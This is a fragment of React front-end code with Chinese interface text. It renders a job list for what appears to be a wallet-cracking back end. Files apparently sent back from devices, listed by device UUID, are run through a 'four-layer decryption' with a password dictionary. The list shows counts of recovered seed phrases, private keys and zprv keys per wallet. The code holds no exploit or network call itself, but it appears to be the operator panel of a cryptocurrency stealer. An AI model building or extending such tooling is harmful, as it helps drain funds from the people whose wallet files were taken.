          sub="每一单都是一次独立的四层解密，结果按钱包分组"
          right={
            <div className="flex items-center gap-2">
              <button onClick={() => setDictOpen(true)} className="btn-ghost btn-xs px-2.5 text-[11.5px]">
                <Icon n="note" className="h-3.5 w-3.5" /> 字典
              </button>
              <button onClick={() => load()} className="btn-ghost btn-xs px-2.5 text-[11.5px]">
                <Icon n="refresh" className="h-3.5 w-3.5" /> 刷新
              </button>
            </div>
          }
        />

        <div className="flex flex-wrap items-center gap-2 px-5 pb-3">
          <div className="relative min-w-[180px] flex-1">
            <Icon n="search" className="pointer-events-none absolute left-2.5 top-1/2 h-3.5 w-3.5 -translate-y-1/2 text-dim" />
            <input value={q} onChange={(e) => { setPage(1); setQ(e.target.value); }} placeholder="搜备注、文件、设备、钱包"
              className="w-full rounded-lg border border-white/10 bg-black/30 py-2 pl-8 pr-3 text-[12px] text-txt outline-none placeholder:text-dim focus:border-gold/40" />
          </div>
          <div className="flex gap-1">
            {[['', '全部'], ['running', '解密中'], ['done', '已完成'], ['failed', '失败']].map(([k, t]) => (
              <button key={k} onClick={() => { setPage(1); setStatus(k); }}
                className={`rounded-lg border px-2.5 py-[6px] text-[11.5px] transition ${status === k ? 'border-gold/40 bg-gold/10 text-gold' : 'border-white/10 text-muted hover:text-txt'}`}>
                {t}
              </button>
            ))}
          </div>
        </div>

        {loading && !data ? <Skeleton rows={5} /> : (
          <>
            <div className="no-sb hidden overflow-x-auto sm:block">
              <table className="w-full min-w-[980px]">
                <thead><tr className="border-b border-white/[.06]">
                  <th className="th">状态</th>
                  <th className="th">任务 / 来源</th>
                  <th className="th">设备</th>
                  <th className="th">识别钱包</th>
                  <th className="th">解出</th>
                  <th className="th">进度</th>
                  <th className="th">耗时</th>
                  <th className="th text-right">操作</th>
                </tr></thead>
                <tbody>
                  {(data && data.list || []).map((j) => {
                    const st = ST[j.status] || ST.queued;
                    const total = (j.counts.mnemonics || 0) + (j.counts.privateKeys || 0) + (j.counts.zprvs || 0);
                    return (
                      <tr key={j.id} className="rowline cursor-pointer transition hover:bg-white/[.02]" onClick={() => setDetail(j.id)}>
                        <td className="td">
                          <span className="flex items-center gap-1.5">
                            <span className={`h-1.5 w-1.5 rounded-full ${st.dot} ${j.status === 'running' ? 'animate-pulse' : ''}`} />
                            <span className={`text-[12px] ${j.status === 'done' ? 'text-emerald-300' : j.status === 'failed' ? 'text-seal2' : 'text-muted'}`}>{st.label}</span>
                          </span>
                        </td>
                        <td className="td max-w-[260px]">
                          <div className="truncate text-[12.5px] text-txt" title={j.name}>{j.name || j.file}</div>
                          <div className="mono mt-0.5 truncate text-[10.5px] text-dim">{j.file} · {sizeText(j.size)}{j.deep ? ' · 深度' : ''}</div>
                        </td>
                        <td className="td max-w-[170px]">
                          {j.device_uuid ? (
                            <button onClick={(e) => { e.stopPropagation(); setPage(1); setQ(j.device_uuid); }}
                              className="mono block w-full truncate text-left text-[11px] text-txt/70 transition hover:text-gold"
                              title={'按这台设备筛选：' + j.device_uuid}>{j.device_uuid}</button>
                          ) : <span className="text-[11px] text-dim">—</span>}
                        </td>
                        <td className="td">
                          <span className="text-[12px] text-txt/85">{fmtNum((j.wallets || []).length)}</span>
                          <span className="ml-1 text-[10.5px] text-dim">命中 {fmtNum((j.hit || []).length)}</span>
                        </td>
                        <td className="td">
                          {total > 0 ? (
                            <span className="text-[12px] text-emerald-300">{total} 条</span>
                          ) : <span className="text-[12px] text-dim">—</span>}
                          {total > 0 && (
                            <div className="text-[10px] text-dim">
                              {[j.counts.mnemonics ? j.counts.mnemonics + '助记' : '', j.counts.privateKeys ? j.counts.privateKeys + '私钥' : '', j.counts.zprvs ? j.counts.zprvs + 'zprv' : ''].filter(Boolean).join(' · ')}
                            </div>
                          )}
                        </td>
                        <td className="td w-[130px]">
                          <Bar pct={j.progress} status={j.status} />
                          <div className="mt-1 text-[10px] text-dim">{STAGE_TEXT[j.stage] || j.stage} · {j.progress}%</div>
                        </td>
                        <td className="td"><span className="mono text-[11.5px] text-muted">{durText(j.elapsed)}</span></td>
                        <td className="td text-right">
                          <div className="flex justify-end gap-1">
                            <button onClick={(e) => { e.stopPropagation(); setDetail(j.id); }} className="btn-ghost btn-xs !px-2">查看</button>
                            {(j.status === 'running' || j.status === 'queued') && (
                              <button onClick={async (e) => {
                                e.stopPropagation();
                                try { await dc.warCancel(j.id); toast('已取消', 'ok'); load({ quiet: true }); }
                                catch (er) { toast(er.message || '取消失败', 'err'); }
                              }} className="btn-ghost btn-xs !px-2 text-seal2">取消</button>
                            )}
                            <button onClick={(e) => { e.stopPropagation(); del(j.id); }} className="btn-ghost btn-xs !px-2 text-seal2">删</button>
                          </div>
                        </td>
                      </tr>
                    );
                  })}
                </tbody>
              </table>
            </div>
            {/* 窄屏用卡片，避免横向拖表格找操作 */}
            <div className="divide-y divide-white/[.045] sm:hidden">
              {(data && data.list || []).map((j) => {
                const st = ST[j.status] || ST.queued;
                const total = (j.counts.mnemonics || 0) + (j.counts.privateKeys || 0) + (j.counts.zprvs || 0);
                return (
                  <div key={j.id} className="px-4 py-3" onClick={() => setDetail(j.id)}>
                    <div className="flex items-center gap-2">
                      <span className={`h-1.5 w-1.5 rounded-full ${st.dot} ${j.status === 'running' ? 'animate-pulse' : ''}`} />
                      <span className={`text-[11.5px] ${j.status === 'done' ? 'text-emerald-300' : j.status === 'failed' ? 'text-seal2' : 'text-muted'}`}>{st.label}</span>
                      <span className="ml-auto text-[10.5px] text-dim">{STAGE_TEXT[j.stage] || j.stage} · {durText(j.elapsed)}</span>
                    </div>
                    <div className="mt-1.5 truncate text-[13px] text-txt">{j.name || j.file}</div>
                    <div className="mono mt-0.5 truncate text-[10.5px] text-dim">{j.file} · {sizeText(j.size)}{j.deep ? ' · 深度' : ''}</div>
                    <div className="mt-2 flex items-center gap-2">
                      <div className="flex-1"><Bar pct={j.progress} status={j.status} /></div>
                      <span className="mono shrink-0 text-[10.5px] text-dim">{j.progress}%</span>
                    </div>
                    <div className="mt-2 flex items-center justify-between gap-2">
                      <span className="min-w-0 truncate text-[11px] text-muted">
                        识别 {fmtNum((j.wallets || []).length)} · 命中 {fmtNum((j.hit || []).length)} · 解出 <span className={total > 0 ? 'text-emerald-300' : 'text-dim'}>{total} 条</span>
                      </span>
                      <div className="flex shrink-0 gap-1">
                        <button onClick={(e) => { e.stopPropagation(); setDetail(j.id); }} className="btn-ghost btn-xs !px-2">查看</button>
                        {(j.status === 'running' || j.status === 'queued') && (
                          <button onClick={async (e) => {
                            e.stopPropagation();
                            try { await dc.warCancel(j.id); toast('已取消', 'ok'); load({ quiet: true }); }
                            catch (er) { toast(er.message || '取消失败', 'err'); }
                          }} className="btn-ghost btn-xs !px-2 text-seal2">取消</button>
                        )}
                        <button onClick={(e) => { e.stopPropagation(); del(j.id); }} className="btn-ghost btn-xs !px-2 text-seal2">删</button>
                      </div>
                    </div>
                  </div>
                );
              })}
            </div>
            {!(data && data.list || []).length && (
              <Empty text="还没有解密任务 · 上面选个回传文件就能开跑" icon="wallet" />
            )}
            {data && data.total > 0 && (
              <Pagination page={data.page} size={data.size} total={data.total}
                onChange={(p) => { setPage(p); load({ page: p }); }}
                onSize={(n) => { setSize(n); setPage(1); load({ page: 1, size: n }); }} />
            )}
          </>
        )}
      </Card>

      {detail && <JobDrawer id={detail} onClose={() => setDetail('')} onChanged={() => load({ quiet: true })} />}
      <DictModal open={dictOpen} onClose={() => setDictOpen(false)} />
    </div>
  );
}
